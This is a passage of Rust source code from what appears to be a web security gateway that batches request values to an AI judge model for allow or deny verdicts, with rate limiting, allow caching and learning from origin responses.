            shown.push(value_entry(
                value,
                seen.is_some(),
                verified,
                &ranked,
                turn.secret,
                tuning.secret_words,
                place,
            ));
        }
        PlannedValues {
            values,
            shown,
            all_known,
            attempted,
            unplaceable,
        }
    }

    /// Records an unverified request value's digest in `echo` (tier rejection), `typed`
    /// (structured input kept only for JSON identifier fields), or `sent` (reference/route or
    /// truncated).
    fn note_echo(
        value: &crate::values::RequestValue,
        digest: Digest16,
        truncated: bool,
        turned_down: bool,
        sent: &mut Vec<Digest16>,
        typed: &mut Vec<Digest16>,
        echo: &mut Vec<Digest16>,
    ) {
        let kind = value_kind(&value.at, value.key.as_deref(), &value.value);
        if turned_down {
            echo.push(digest);
        } else if !truncated && kind == "input" {
            typed.push(digest);
        } else {
            sent.push(digest);
        }
    }

    fn model_row(&self, turn: &Turn<'_>) -> JevRecord {
        JevRecord {
            prompt: self.prompt_for(turn).id().to_owned(),
            model: self.jev.model(),
            route: self.jev.route(),
            timeout_ms: millis_u32(turn.tuning.jev_timeout),
            ..JevRecord::default()
        }
    }

    fn model_batches(
        turn: &Turn<'_>,
        snapshot: &Snapshot,
        values: Vec<StateValue>,
        logical: &str,
        verified_rule: Option<&xshield_core::context::authorization::Rule>,
    ) -> Result<Batched, JudgeError> {
        let request = turn.request;
        let tuning = turn.tuning;
        let entries: Vec<String> = snapshot
            .entries
            .iter()
            .map(|entry| entry.path.clone())
            .collect();
        let input = StateInput {
            entry_matched: turn.entry,
            session_age_seconds: snapshot.age,
            entries_passed: &entries,
            recent: snapshot.recent.iter().collect(),
            method: request.method,
            path: logical,
            values,
            truncated: turn.extracted.truncated,
            credential: turn.secret,
            secret_words: tuning.secret_words,
            function: turn.function.as_ref().and_then(FunctionView::state),
            authorization: verified_rule,
        };
        build_states_with_business(&input, turn.business)
    }

    /// Steps 6 and 7: asks Jev within the limits and reads its answer. Returns
    /// the verdict with the record of the call.
    async fn ask_jev(
        &self,
        turn: &Turn<'_>,
        session_id: Option<Digest16>,
        limit_keys: &[Digest16],
        values: Vec<StateValue>,
        trace: &mut Trace,
    ) -> (Verdict, JevRecord) {
        let request = turn.request;
        let tuning = turn.tuning;
        let generation = self.jev.generation();
        let mut row = self.model_row(turn);
        if turn.inspection.is_some() && row.model != assessment::MODEL {
            return unjudged(row, "JEV_NOT_CONFIGURED");
        }
        if turn.business.is_some() && row.model.is_empty() {
            return unjudged(row, "JEV_NOT_CONFIGURED");
        }
        // Checked after `generation` was read: the call is made with that configuration or not
        // at all.
        if self.refuses_external(turn.spec) {
            return unjudged(row, EXTERNAL_REFUSED);
        }
        let snapshot = match self.admit(turn, session_id, limit_keys, trace.action.as_ref()) {
            Ok(snapshot) => snapshot,
            Err(reason) if reason != "JEV_CALL_LIMIT" => {
                if let Some(action) = trace.action.as_mut() {
                    reason.clone_into(&mut action.reason);
                }
                return (Verdict::Unsafe(DecisionPath::NoSession), row);
            }
            // The budget is spent: no call is made, and the request is refused with 429 whatever
            // the site allows (docs/02 section 2.5).
            Err(code) => {
                row.failure = Some(code.to_owned());
                return (Verdict::CallLimited, row);
            }
        };
        if let Some(session) = trace.session.as_mut() {
            session.entries_passed = Some(snapshot.entries.iter().map(entry_trace).collect());
            session.recent = Some(snapshot.recent.iter().map(recent_trace).collect());
        }
        let logical =
            business_ai::display_path(Some(turn.spec), turn.resolved.logical_path(), turn.secret);
        let typed = self.typed_frame(
            turn,
            &snapshot,
            &values,
            &trace.values,
            &logical,
            generation,
        );
        let batched =
            match Self::model_batches(turn, &snapshot, values, &logical, authorization::rule(turn))
            {
                Ok(batched) if turn.visitor_operation() && batched.left_out > 0 => {
                    row.left_out = Some(batched.left_out);
                    return incomplete(trace, row);
                }
                Ok(batched) => batched,
                Err(_) if turn.visitor_operation() => return incomplete(trace, row),
                // A state that does not fit even in batches is refused with 403 whatever the site
                // allows. No call is made, and `on_jev_unavailable` does not apply (docs/02 section 2.4).
                Err(error @ JudgeError::StateTooLarge) => {
                    row.failure = Some(error.to_string());
                    return (Verdict::Unsafe(DecisionPath::JevUnavailable), row);
                }
                Err(error) => return unjudged(row, &error.to_string()),
            };
        // The values do not fit the 16-batch budget, and the route usually carries small request
        // bodies (learned by the learning pass, docs/02 section 2.4). With `over_budget_bodies`
        // at `refuse`, the request is refused whatever `on_jev_unavailable` says (403 in enforce
        // mode), and no call is made. At the default `observe`, Jev judges the batches it can
        // send, as batch 9 does, and the request is forwarded; the verdict then only logs
        // would_block.
        let over_small_route = batched.left_out > 0
            && body_route_key(&logical).is_some_and(|route| tuning.objects.is_small_body(&route));
        if over_small_route
            && tuning.objects.learning().over_budget_bodies == OverBudgetBodies::Refuse
        {
            row.left_out = Some(batched.left_out);
            row.failure = Some(JudgeError::StateTooLarge.to_string());
            return (Verdict::Unsafe(DecisionPath::JevUnavailable), row);
        }
        let mut scope = CallScope::new(
            &row,
            tuning.jev_timeout,
            turn.business.map(|_| request.request_id),
            generation,
        );
        scope.pinned = turn.spec.takeover().map(|_| request.request_id);
        scope.local = turn.local;
        scope.typed = typed.as_deref();
        scope.inspection = turn.inspection;
        let (verdict, mut row) = self
            .call_batches(&scope, batched, trace.business_ai.as_mut())
            .await;
        if turn.business.is_none()
            && matches!(verdict, Verdict::Safe(_))
            && row.left_out.is_none()
            && !turn.visitor_operation()
        {
            self.remember_allow(turn, session_id);
        }
        if over_small_route && matches!(verdict, Verdict::Safe(_)) {
            row.failure = Some(JudgeError::StateTooLarge.to_string());
            return (Verdict::WouldRefuse, row);
        }
        (verdict, row)
    }

    /// The typed input for a model that declares it, or `None` for every other model.
    /// `values` holds one entry per request value that is not inert, in request order.
    fn typed_frame(
        &self,
        turn: &Turn<'_>,
        snapshot: &Snapshot,
        values: &[StateValue],
        shown: &[TraceValue],
        logical: &str,
        generation: u64,
    ) -> Option<Vec<typed::Frame>> {
        let business = turn.business?;
        if typed::generation(&self.jev) != Some(generation) {
            return None;
        }
        let references = turn
            .extracted
            .values
            .iter()
            .zip(turn.prepared_values)
            .filter(|(value, _)| !value.inert)
            .zip(values)
            .map(|((raw, prepared), shown)| typed::Reference {
                link: prepared.digest,
                text: &raw.value,
                key: raw.key.as_deref(),
                shown,
            })
            .collect::<Vec<_>>();
        let input = StateInput {
            entry_matched: turn.entry,
            session_age_seconds: snapshot.age,
            entries_passed: &[],
            recent: snapshot.recent.iter().collect(),
            method: turn.request.method,
            path: logical,
            values: Vec::new(),
            truncated: turn.extracted.truncated || turn.request.body_over_limit,
            credential: turn.secret,
            secret_words: turn.tuning.secret_words,
            function: None,
            authorization: None,
        };
        let function = match &turn.function {
            Some(view) if view.attempt => "admin_only",
            Some(view) if view.unknown => "unknown",
            Some(_) => "known",
            None => "undeclared",
        };
        // `/his3/` is where the application lives, and no record of it.
        let below = turn.spec.below_home(logical);
        let segments = |path: &str| path.split('/').filter(|part| !part.is_empty()).count();
        let home = segments(logical).saturating_sub(segments(below));
        let record = |at: &str| {
            let index = at.strip_prefix("path[").and_then(|at| at.strip_suffix(']'));
            index
                .and_then(|at| at.parse::<usize>().ok())
                .is_some_and(|at| at >= home)
        };
        let facts = typed::Facts {
            path: shown.iter().filter(|value| record(&value.at)).collect(),
            role: snapshot.role,
            function,
        };
        typed::Frame::build(&input, business, &references, &facts)
    }

    /// Makes one call per batch, at most [`JEV_PARALLEL_MAX`] at a time, and merges the answers
    /// (docs/02 section 2.5). The verdict does not depend on the order the calls finish in. A
    /// denial decides the request at once: the calls still waiting are dropped, not awaited. Values
    /// left out of the batches are counted in the record and keep the request out of the cache.
    async fn call_batches(
        &self,
        scope: &CallScope<'_>,
        batched: Batched,
        audit: Option<&mut TraceBusinessAi>,
    ) -> (Verdict, JevRecord) {
        let Batched {
            mut states,
            left_out,
        } = batched;
        if let Some(frames) = scope.typed {
            // The typed input holds every value, so each call only repeats a state.
            states = states.into_iter().cycle().take(frames.len()).collect();
        }
        let started = Instant::now();
        let total = states.len();
        let mut calls = stream::iter(states.into_iter().enumerate())
            .map(|(index, (state, trim))| self.call_batch(index, state, trim, scope))
            .buffer_unordered(JEV_PARALLEL_MAX);
        let mut answers = Vec::with_capacity(total);
        while let Some(answer) = calls.next().await {
            let denied = answer.kind == Kind::Deny;
            answers.push(answer);
            if denied {
                break;
            }
        }
        drop(calls);
        let Some(position) = decisive(&answers) else {
            return unjudged(scope.template.clone(), "JEV_UNKNOWN");
        };
        let usage = if total > 1 {
            merged_usage(&answers, position)
        } else {
            None
        };
        let supported = answers.iter().all(|a| a.info.references_supported);
        let all_returned = answers.len() == total;
        let finished = answers.iter().filter(|a| a.kind != Kind::Failed).count();
        let complete = all_returned && answers.iter().all(|a| a.info.references_complete);
        let assessment = if scope.template.model == assessment::MODEL {
            assessment::aggregate(&answers, left_out > 0)
        } else {
            None
        };
        let BatchAnswer {
            index,
            mut kind,
            mut row,
            mut info,
        } = answers.swap_remove(position);
        // A revision can change after the last transport check, including
        // while parsing a reply or collecting the remaining parallel calls.
        if assessment.is_some()
            && matches!(kind, Kind::Allow | Kind::Unknown)
            && !assessment::available(&self.jev, scope)
        {
            kind = Kind::Failed;
            row.conclusion = None;
            row.failure = Some("JEV_CHANGED".into());
            info.reason = None;
        } else if assessment.is_some() && left_out > 0 && kind == Kind::Allow {
            // Omitted values were never presented. Keep the returned scores
            // for audit, but do not turn the sent subset into a full allow.
            kind = Kind::Unknown;
            row.conclusion = Some(Conclusion::Unknown);
            row.failure = Some("JEV_UNKNOWN".into());
            info.reason = None;
        }
        row.request_bytes = u32::try_from(scope.sent.load(Ordering::Relaxed)).ok();
        row.millis = elapsed_millis(started);
        if total > 1 {
            row.batches = u16::try_from(total).ok();
            row.batch = u16::try_from(index + 1).ok();
            row.usage = usage;
        }
        row.left_out = (left_out > 0).then_some(left_out);
        if let Some(audit) = audit {
            audit.assessment = assessment.filter(|_| kind != Kind::Failed);
            audit.finished_batches = u32::try_from(finished).unwrap_or(u32::MAX);
            audit.partial |= !all_returned || finished < total;
            scope.record(audit, &row, info, total, supported, complete);
        }
        match kind {
            Kind::Allow => (Verdict::Safe(DecisionPath::JevAllow), row),
            Kind::Deny => (Verdict::Unsafe(DecisionPath::JevDeny), row),
            Kind::Unknown | Kind::Failed => {
                let code = row
                    .failure
                    .clone()
                    .unwrap_or_else(|| "JEV_UNKNOWN".to_owned());
                unjudged(row, &code)
            }
        }
    }

    /// Whether nothing of this site may go to the model in use: the site opens its
    /// application's own encryption, and the model is a hosted one. A changed address is a
    /// model someone deployed themselves.
    fn refuses_external(&self, spec: &SiteSpec) -> bool {
        spec.takeover().is_some()
            && [GATEWAY_JEV_ENDPOINT, DIRECT_JEV_ENDPOINT].contains(&self.jev.endpoint().as_str())
    }

    async fn transmit_batch(
        &self,
        body: &[u8],
        scope: &CallScope<'_>,
    ) -> Result<Vec<u8>, JevFailure> {
        let body_bytes = u64::try_from(body.len()).unwrap_or(u64::MAX);
        let mut attempts = 0;
        loop {
            attempts += 1;
            let started = Instant::now();
            let started_call = || {
                scope.sent.fetch_add(body_bytes, Ordering::Relaxed);
                scope.attempt(attempts == 1);
            };
            let result = if let Some(request_id) = scope.request_id.or(scope.pinned) {
                self.jev
                    .ask_current(
                        body.to_vec(),
                        scope.timeout,
                        request_id,
                        scope.generation,
                        &started_call,
                    )
                    .await
            } else {
                started_call();
                self.jev.ask(body.to_vec(), scope.timeout).await
            };
            if scope.template.model == assessment::MODEL {
                if self.jev.generation() != scope.generation {
                    return Err(JevFailure::NotConfigured);
                }
                if result.is_ok() && started.elapsed() >= scope.timeout {
                    return Err(JevFailure::Timeout);
                }
            }
            match result {
                Err(JevFailure::Timeout) if attempts < JEV_TIMEOUT_ATTEMPTS => {}
                reply => return reply,
            }
        }
    }

    /// One call for one batch: its state goes to Jev, and the reply is read into the batch's
    /// record, which fills the same fields a single call always filled.
    fn batch_body(&self, index: usize, state: &str, scope: &CallScope<'_>) -> Option<Vec<u8>> {
        let template = scope.template;
        if template.model == assessment::MODEL && !assessment::available(&self.jev, scope) {
            return None;
        }
        let prompt = if scope.request_id.is_some() {
            &self.business_prompt
        } else {
            &self.prompt
        };
        let mut body = request_body(&template.model, state, prompt);
        if let Some(local) = scope.local
            && (business::local::generation(&self.jev) != Some(scope.generation)
                || template.model != business::local::MODEL
                || !local.attach(scope.generation, &mut body))
        {
            return None;
        }
        if let Some(typed) = scope.typed
            && (template.model != typed::MODEL
                || typed::generation(&self.jev) != Some(scope.generation)
                || !typed
                    .get(index)
                    .is_some_and(|frame| frame.attach(&mut body)))
        {
            return None;
        }
        Some(body)
    }

    async fn call_batch(
        &self,
        index: usize,
        state: String,
        trim: u8,
        scope: &CallScope<'_>,
    ) -> BatchAnswer {
        let Some(body) = self.batch_body(index, &state, scope) else {
            return BatchAnswer {
                index,
                kind: Kind::Failed,
                info: ReplyInfo::default(),
                row: JevRecord {
                    failure: Some("JEV_CHANGED".into()),
                    ..scope.template.clone()
                },
            };
        };
        let mut row = JevRecord {
            trim: Some(trim),
            state: Some(state),
            request_bytes: u32::try_from(body.len()).ok(),
            ..scope.template.clone()
        };
        let started = Instant::now();
        let reply = self.transmit_batch(&body, scope).await;
        row.millis = elapsed_millis(started);
        let reply = match reply {
            Ok(reply) => reply,
            Err(failure) => {
                if let Some((status, body)) = failure_reply(&failure) {
                    row.http_status = Some(status);
                    if scope.request_id.is_none() {
                        row.response = Some(lenient_text(body));
                    }
                }
                row.failure = Some(failure_code(&failure).to_owned());
                return BatchAnswer {
                    index,
                    kind: Kind::Failed,
                    info: ReplyInfo::default(),
                    row,
                };
            }
        };
        row.http_status = Some(200);
        let decoded = if let Some(id) = scope.request_id {
            crate::state::parse_business_response(&reply, row.state.as_deref().unwrap_or_default())
                .map(|mut parsed| {
                    let info = ReplyInfo {
                        assessment: (scope.template.model == assessment::MODEL).then(|| {
                            assessment::check(&mut parsed, &reply, id, &body, scope.inspection)
                        }),
                        references_supported: parsed.references_supported,
                        references_complete: parsed.references_complete,
                        reason: parsed.reason,
                    };
                    (parsed.answers, parsed.conclusion, info)
                })
        } else {
            row.response = Some(lenient_text(&reply));
            parse_response(&reply).map(|answers| {
                let conclusion = conclude(&answers);
                (answers, conclusion, ReplyInfo::default())
            })
        };
        let (answers, conclusion, info) = match decoded {
            Ok(decoded) => decoded,
            Err(error) => {
                row.failure = Some(error.to_string());
                return BatchAnswer {
                    index,
                    kind: Kind::Failed,
                    info: ReplyInfo::default(),
                    row,
                };
            }
        };
        let Answers {
            access,
            attack,
            usage,
        } = answers;
        row.access = access;
        row.attack = attack;
        row.usage = if scope.request_id.is_some() {
            None
        } else {
            usage
        };
        row.conclusion = Some(conclusion);
        let kind = match conclusion {
            Conclusion::Allow => Kind::Allow,
            Conclusion::Deny => Kind::Deny,
            Conclusion::Unknown => {
                row.failure = Some("JEV_UNKNOWN".to_owned());
                Kind::Unknown
            }
        };
        BatchAnswer {
            info,
            index,
            kind,
            row,
        }
    }

    /// Keeps Jev's allow for the cache window under the session that asked (docs/01 section 1.4
    /// step 5). A request with unread values or an unknown interface is never cached.
    fn remember_allow(&self, turn: &Turn<'_>, session_id: Option<Digest16>) {
        let request = turn.request;
        let tuning = turn.tuning;
        // An attempt is never remembered: a model that did not answer DENY for it must not settle the next one.
        let attempt = turn.function.as_ref().is_some_and(|view| view.attempt);
        if tuning.cache_ms == 0
            || turn.resolved.is_unknown()
            || turn.extracted.truncated
            || attempt
            || authorization::rule(turn).is_some()
        {
            return;
        }
        // The header and cookie values that were judged with the request are kept as well, so the
        // same value does not call Jev again (docs/01 section 1.3).
        let headers: Vec<Digest16> = turn
            .extracted
            .values
            .iter()
            .filter(|value| is_header_at(&value.at))
            .map(|value| self.header_digest(value))
            .collect();
        let mut guard = turn.site.lock();
        if session_id.is_none() && !guard.store.contains(&turn.address, request.now_ms) {
            if turn.visitor.is_some() {
                return;
            }
            guard = self.ensure_room_for(turn.site, guard, 1, request.now_ms);
        }
        let before = guard.store.len();
        let session = match session_id {
            Some(id) => guard.store.existing(id, request.now_ms),
            None => Some(
                guard
                    .store
                    .session(turn.address, turn.origin, request.now_ms),
            ),
        };
        if let Some(session) = session {
            let source = request_number(request.request_id);
            session.cache_allow(*turn.cache_key, request.now_ms, tuning.cache_ms, source);
            for digest in headers {
                session.cache_allow(digest, request.now_ms, tuning.cache_ms, source);
            }
        }
        self.sync_store(before, &mut guard.store);
    }

    /// Spends one Jev call from the limiter and copies the session context the
    /// state and the trace are built from. The error is the code of the reason
    /// no call may be made.
    ///
    /// Reads the session snapshot from the site first and releases the site
    /// lock before acquiring `self.limiter`, so site locks and the rate limiter
    /// lock are never nested and HMACs are never computed under any lock.
    fn admit(
        &self,
        turn: &Turn<'_>,
        session_id: Option<Digest16>,
        limit_keys: &[Digest16],
        action: Option<&TraceAction>,
    ) -> Result<Snapshot, &'static str> {
        let request = turn.request;
        let tuning = turn.tuning;
        let (origin, original_budget, snapshot) = self.with_site(turn.site, |state| {
            if let Some(action) = action {
                turn.check_source(state, action)?;
            }
            let live_id = session_id.filter(|id| state.store.contains(id, request.now_ms));
            let origin = live_id.and_then(|id| state.store.origin_of(&id, request.now_ms));
            // Credential rotation must keep charging the original allowance, including
            // for a deferred analysis of a local denial. Visitor contexts have no budget.
            let original_budget = live_id
                .and_then(|id| state.store.existing(id, request.now_ms))
                .and_then(|session| session.budget())
                .filter(|key| !limit_keys.contains(key));
            // Visitor history belongs in the snapshot, but only a business session changes the budget.
            let snapshot = live_id
                .or_else(|| turn.visitor.map(|visitor| visitor.id))
                .and_then(|id| state.store.existing(id, request.now_ms))
                .map(|session| Snapshot {
                    age: session.age_seconds(request.now_ms),
                    entries: session.entries_passed().to_vec(),
                    recent: session
                        .recent(RECENT_IN_STATE)
                        .into_iter()
                        .cloned()
                        .collect(),
                    role: match session.identity().tag().and_then(|tag| tag.role) {
                        Some(_) if session.identity().is_admin() => "admin",
                        Some(_) => "ordinary",
                        None => "undeclared",
                    },
                })
                .unwrap_or_default();
            Ok::<_, &'static str>((origin, original_budget, snapshot))
        })?;
        let origin_budget_key = origin.map(|origin| self.key.mac("address-sessions", &origin));
        let allowed = {
            let mut limiter = self.limiter.lock().unwrap_or_else(PoisonError::into_inner);
            // A session's call also counts against all the sessions of the address that created
            // it, and against each of `limit_keys`. Any of these being spent refuses the call and
            // none is charged, so a session that used up its own does not use up its neighbours'
            // share of the address's.
            let wanted: Vec<(Digest16, u32)> = match origin_budget_key {
                Some(origin_key) => std::iter::once((
                    origin_key,
                    tuning.session_calls.saturating_mul(ADDRESS_SESSIONS_FACTOR),
                ))
                .chain(
                    limit_keys
                        .iter()
                        .copied()
                        .chain(original_budget)
                        .map(|key| (key, tuning.session_calls)),
                )
                .collect(),
                None => limit_keys
                    .iter()
                    .map(|key| (*key, tuning.address_calls))
                    .collect(),
            };
            limiter.allow_all(&wanted, request.now_ms)
        };
        if !allowed {
            return Err("JEV_CALL_LIMIT");
        }
        Ok(snapshot)
    }

    /// The key a header or cookie value that Jev allowed is kept under in the session's allow
    /// cache: the position (which holds the header or cookie name) and the value.
    fn header_digest(&self, value: &RequestValue) -> Digest16 {
        self.key.mac(
            "header-allow",
            format!("{}\0{}", value.at, value.value).as_bytes(),
        )
    }

    /// Appends the request's header and cookie values to `extracted`, leaving out each one the
    /// session (or the address context of an entry request) already had allowed with the same name
    /// and value, so a stable value does not call Jev on every request (docs/01 section 1.3).
    fn add_header_values(
        &self,
        site_entry: &SiteEntry,
        context: Option<Digest16>,
        site: &SiteSpec,
        request: &RequestFacts<'_>,
        tuning: &Tuning<'_>,
        extracted: &mut ExtractedRequest,
    ) {
        let found = extract_headers(request.headers, site.session(), tuning.secret_words);
        if context.is_none() || tuning.cache_ms == 0 || found.is_empty() {
            extracted.values.extend(found);
            return;
        }
        let digests: Vec<Digest16> = found
            .iter()
            .map(|value| self.header_digest(value))
            .collect();
        let allowed: Vec<bool> = {
            let mut guard = site_entry.lock();
            match context.and_then(|id| guard.store.existing(id, request.now_ms)) {
                Some(session) => digests
                    .iter()
                    .map(|digest| session.cached_allow(digest, request.now_ms).is_some())
                    .collect(),
                None => vec![false; digests.len()],
            }
        };
        extracted.values.extend(
            found
                .into_iter()
                .zip(allowed)
                .filter_map(|(value, allowed)| (!allowed).then_some(value)),
        );
    }

    /// The allow cache key: the method, the logical path and the request values.
    /// The interface name is part of the logical path, so two methods that take
    /// the same values never share an allow. The key also names the site's object
    /// map: a map change can turn the same request into a different judgement, so
    /// an allow made under the old map must not be reused under the new one. And it
    /// names whether the session is an administrator's: an administrator's admin-tier
    /// proofs stop proving once the role changes, so an allow made under one flag is
    /// not reused under the other. And it names the session's organisation: an organisation
    /// list proves a right only in the organisation it was shown in, so an allow made under
    /// one organisation is not reused after the session switches to another.
    fn cache_key(
        &self,
        request: &RequestFacts<'_>,
        resolved: &Resolved,
        values: &[crate::values::RequestValue],
        policy: &[u8],
        admin: bool,
        org: Option<Digest16>,
    ) -> Digest16 {
        let mut parts: Vec<String> = values
            .iter()
            .map(|v| format!("{}={}", v.at, v.value))
            .collect();
        parts.sort_unstable();
        let org = org.map_or_else(String::new, |org| {
            org.iter().fold(String::new(), |mut hex, byte| {
                let _ = std::fmt::Write::write_fmt(&mut hex, format_args!("{byte:02x}"));
                hex
            })
        });
        let text = format!(
            "{}\0{}\0{}\0{org}\0{}",
            request.method,
            resolved.logical_path(),
            u8::from(admin),
            parts.join("\0")
        );
        self.key.mac("cache", &[policy, text.as_bytes()].concat())
    }

    /// Remembers what the origin returned (docs/01 section 1.4 step 8) and
    /// says what it taught (docs/07 section 7.4.3).
    ///
    /// Only 2xx responses teach values. A redirect that issues a credential (a
    /// login form answering `302` with `Set-Cookie`) creates the new session,
    /// empty. A failed request teaches nothing. Nor does a response to a request
    /// the gateway would refuse (observe mode forwards it): its values are not
    /// learned and nothing it declares is kept, as if the request had never
    /// reached the origin (docs/07 section 7.4.6).
    pub fn observe(&self, site: &SiteSpec, observation: &Observation<'_>) -> ObservationSummary {
        // Direct, synchronous observations predate dispatch bindings. A
        // credential excludes visitor actions and anonymous asset learning.
        if observation.credential.is_some() {
            self.observe_context(site, observation, None, None, true, None)
        } else {
            self.observe_with_visitor(site, observation, None, false)
        }
    }

    /// Anonymous entries learn into the visitor's own context. A bundle can
    /// only declare more dependencies, never a user, a login or business data.
    pub fn observe_with_visitor(
        &self,
        site: &SiteSpec,
        observation: &Observation<'_>,
        visitor: Option<Visitor>,
        collect: bool,
    ) -> ObservationSummary {
        self.observe_bound(site, observation, visitor, collect, None)
    }

    /// Associate an origin response with the in-memory session active at dispatch.
    pub fn observe_bound(
        &self,
        site: &SiteSpec,
        observation: &Observation<'_>,
        visitor: Option<Visitor>,
        collect: bool,
        bound: Option<Digest16>,
    ) -> ObservationSummary {
        let visitor = visitor.filter(|_| observation.credential.is_none());
        let bundle = visitor.is_some_and(Visitor::asset);
        let visitor_action = observation.credential.is_none()
            && site.visitor_actions().is_some_and(|a| {
                a.rules
                    .iter()
                    .any(|r| r.key.split_once(' ') == Some((observation.method, observation.path)))
                    || (a.mode == ActionMode::Active
                        && a.successor(observation.method, observation.path)
                            .is_some_and(|(_, next)| next.mode == ActionMode::Active))
            });
        let mut sheets = Vec::new();
        let collect_styles = collect
            && !bundle
            && !visitor_action
            && site.business_ai().is_some()
            && site.is_exact_entry(observation.path)
            && visitor.is_some_and(|v| {
                v.eligible && v.live() && v.authority.is_some() && v.fetch == PageFetch::Document
            });
        let summary = if bundle || visitor_action {
            let mut summary = ObservationSummary::new(
                observation.content_type.map(str::to_owned),
                observation.body.len() as u64,
                Observed::Skipped,
            );
            summary.skip = observation
                .unread
                .or_else(|| (!visitor_action).then_some(Skip::ContentType));
            summary.after_would_block = observation.would_block;
            summary
        } else {
            self.observe_context(
                site,
                observation,
                visitor,
                bound,
                false,
                collect_styles.then_some(&mut sheets),
            )
        };
        if !(observation.would_block || site.strict_entries() && observation.skip_learning)
            && observation.status == 200
            && let Some(v) = visitor
        {
            let paths = if collect {
                crate::assets::references(
                    &self.key,
                    observation.path,
                    observation.content_type.unwrap_or_default(),
                    observation.body,
                    bundle,
                )
            } else {
                HashSet::new()
            };
            let source = request_number(observation.request_id);
            if collect {
                self.publish_files(site, observation, &paths, bundle);
            }
            let evidence = crate::actions::Evidence::prepare(
                site,
                &self.key,
                v.authority,
                v.source,
                observation,
                collect && v.eligible,
                &paths,
            );
            if (collect_styles || !paths.is_empty() || !evidence.is_empty())
                && let Some(context) = self
                    .site(site.name())
                    .lock()
                    .store
                    .existing(v.id, observation.now_ms)
            {
                if collect_styles {
                    context.styles = styles::Page::new(&self.key, observation, v, sheets);
                }
                for observation in &evidence {
                    context.pages.record(observation);
                }
                for path in paths {
                    if context.assets.len() == crate::assets::MAX
                        && !context.assets.contains_key(&path)
                    {
                        continue;
                    }
                    context.assets.insert(path, source);
                }
            }
        }
        summary
    }

    // Called with the site lock held through publication or revocation. A
    // cookie can name a later login even when its owner digest is unchanged.
    fn response_matches(
        store: &mut ContextStore,
        site: &SiteSpec,
        owner: Option<Digest16>,
        bound: Option<Digest16>,
        request_id: u128,
        now: u64,
    ) -> bool {
        if site.business_ai().is_none() {
            return bound.is_none() || bound == owner;
        }
        owner == bound
            && bound.is_none_or(|id| {
                store.existing(id, now).is_some_and(|session| {
                    session
                        .business
                        .as_ref()
                        .is_some_and(|state| state.awaiting_response(request_id, now))
                })
            })
    }

    // The steps for one response stay in one function, in the order they happen: learning, then
    // the identity and the exposure alert that read what was just learned.
    #[allow(clippy::too_many_lines)]
    fn observe_context(
        &self,
        site: &SiteSpec,
        observation: &Observation<'_>,
        visitor: Option<Visitor>,
        bound: Option<Digest16>,
        immediate: bool,
        styles: Option<&mut Vec<Digest16>>,
    ) -> ObservationSummary {
        let routed = routed_observation(observation);
        let resolved: &Resolved = &routed;
        let logical = resolved.entry_path();
        let bytes = u64::try_from(observation.body.len()).unwrap_or(u64::MAX);
        let mut summary = ObservationSummary::new(
            observation.content_type.map(str::to_owned),
            bytes,
            Observed::Skipped,
        );
        summary.after_would_block = observation.would_block;
        let issued = observation
            .issued_credential
            .filter(|credential| !credential.is_empty());
        let scope = site.policy_scope();
        let issued_id = issued.map(|credential| self.session_key(scope, credential));
        summary.issued_session = issued_id.as_ref().map(label);
        // The request side knows the actual query, body and method overrides.
        // A matching path alone cannot classify a strict entry as a public file.
        if observation.unread == Some(Skip::Bypass)
            || (!site.strict_entries()
                && logical.is_some_and(|path| {
                    site.matching_method_bypass(observation.method, path)
                        .is_some()
                }))
        {
            summary.skip = Some(Skip::Bypass);
            return summary;
        }
        let site_entry = self.site(site.name());
        let success = (200..300).contains(&observation.status);
        let origin = self.origin_key(observation.client);
        let entry = logical.is_some_and(|path| {
            site.matching_method_entry(observation.method, path)
                .is_some()
        });
        // Other 3xx responses (notably 304) can renew an existing login
        // but cannot bootstrap one or contribute a representation.
        let renewal_only = site.business_ai().is_some()
            && (300..400).contains(&observation.status)
            && !matches!(observation.status, 301 | 302 | 303 | 307 | 308);
        let issuing_redirect = issued.is_some()
            && (300..400).contains(&observation.status)
            && (!renewal_only || bound.is_some());
        let mut origin_evidence = site.business_ai().map(|_| {
            business::OriginEvidence::extract_for(
                &self.key,
                site,
                observation,
                self.local_context(),
            )
        });
        if let (Some(sheets), Some(offer)) = (styles, &origin_evidence) {
            sheets.extend_from_slice(offer.visitor_styles());
        }
        if site.strict_entries()
            && !observation.would_block
            && (observation.status == 401
                || (success || issuing_redirect)
                    && is_logout_path(resolved.logical_path())
                    && !self.record_signoff(site, bound, observation, origin_evidence.as_ref()))
        {
            self.revoke_response(
                site,
                observation.credential,
                bound,
                observation.request_id,
                observation.now_ms,
            );
            summary.skip = Some(Skip::Status);
            return summary;
        }
        // Somebody signed in again on the session that the browser already had.
        // What it was shown before may have been for another person.
        let signed_in = site.business_ai().is_some()
            && entry
            && issued.is_none()
            && !observation.would_block
            && (success || (300..400).contains(&observation.status) && !renewal_only)
            && (observation.method == "POST" && observation.password
                || business::signs_in(observation.method, observation.path));
        let bound = bound.filter(|_| {
            if signed_in {
                self.revoke_response(
                    site,
                    observation.credential,
                    bound,
                    observation.request_id,
                    observation.now_ms,
                );
            }
            !signed_in
        });
        if !success {
            summary.skip = Some(Skip::Status);
        }
        if !(success || issuing_redirect) {
            self.learn_redirect(site, bound, observation, origin_evidence.as_ref());
            self.cancel_business(site, bound, observation.request_id, observation.now_ms);
            self.cancel_authorization(
                site,
                observation.credential,
                observation.request_id,
                observation.now_ms,
            );
            return summary;
        }
        // A request the gateway would refuse teaches its response nothing (docs/07 section 7.4.6).
        if observation.would_block || (site.strict_entries() && observation.skip_learning) {
            self.cancel_business(site, bound, observation.request_id, observation.now_ms);
            self.cancel_authorization(
                site,
                observation.credential,
                observation.request_id,
                observation.now_ms,
            );
            // A redirect that issues a credential is not a 2xx, so its status reason stays. Nothing here
            // recognizes a credential (docs/07 section 7.4.6).
            summary.skip = summary.skip.or(Some(Skip::WouldBlock));
            return summary;
        }
        let ResponseFacts {
            mut values,
            mut credentials,
            shape,
        } = if success {
            read_body(&mut summary, observation)
        } else {
            ResponseFacts::default()
        };
        self.count_values(site, observation, resolved, &values, &mut summary);
        // The exposure alert reads the response as the origin sent it, echo included: an origin
        // that returns another user's contact details with the id the client asked for still
        // discloses them. Learning, held logins, identity claims, and address contexts read the
        // filtered values instead (docs/01 section 1.2).
        let as_sent = values.clone();
        let request = format!("{} {}", observation.method, resolved.logical_path());
        if observation.skip_learning {
            values.clear();
            credentials.clear();
        } else {
            let filter = EchoFilter::new(&self.key, &request, summary.observed, site, observation);
            values.retain(|value| filter.keep(value));
            credentials.retain(|candidate| filter.keep(candidate));
        }

        // The recent requests are only ever shown (to Jev and in the log), so a path that carries
